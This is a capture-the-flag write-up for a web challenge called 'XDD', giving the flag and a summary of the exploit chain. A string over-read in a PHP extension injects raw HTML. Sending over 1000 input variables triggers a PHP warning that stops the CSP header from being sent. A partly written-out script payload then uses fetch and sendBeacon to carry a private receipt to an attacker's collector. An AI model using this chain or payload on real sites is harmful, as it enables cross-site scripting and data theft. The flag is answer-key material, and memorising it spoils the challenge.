# XDD — Submission

**Flag:** `NHNC{can_u_imagine_such_a_chain_for_xss_lol}`

**TL;DR:** The `folio.so` extension has a returned-string over-read (`name=b"''''"+p16(len), memo=b""`, `carry=<raw HTML>`) that injects attacker-controlled **raw HTML** into the note body. The page's strict per-response CSP (`script-src 'nonce-…'`) blocks a plain `<script>` — so instead of defeating the nonce, we **suppress the CSP header entirely**: sending a request with **>1000 input variables** triggers PHP's `max_input_vars` startup warning, which prints to the body *before* `common.php` sets the CSP header ("headers already sent") → the response has **no CSP**. The injected `<script>fetch('/archive/receipt')…sendBeacon(collector)</script>` then runs nonce-free in the review bot, exfiltrating the private receipt (the flag).

Verified live against the instancer (fire + verify, nonce round-trip). Winning script: `solve/solve_xdd.py`.
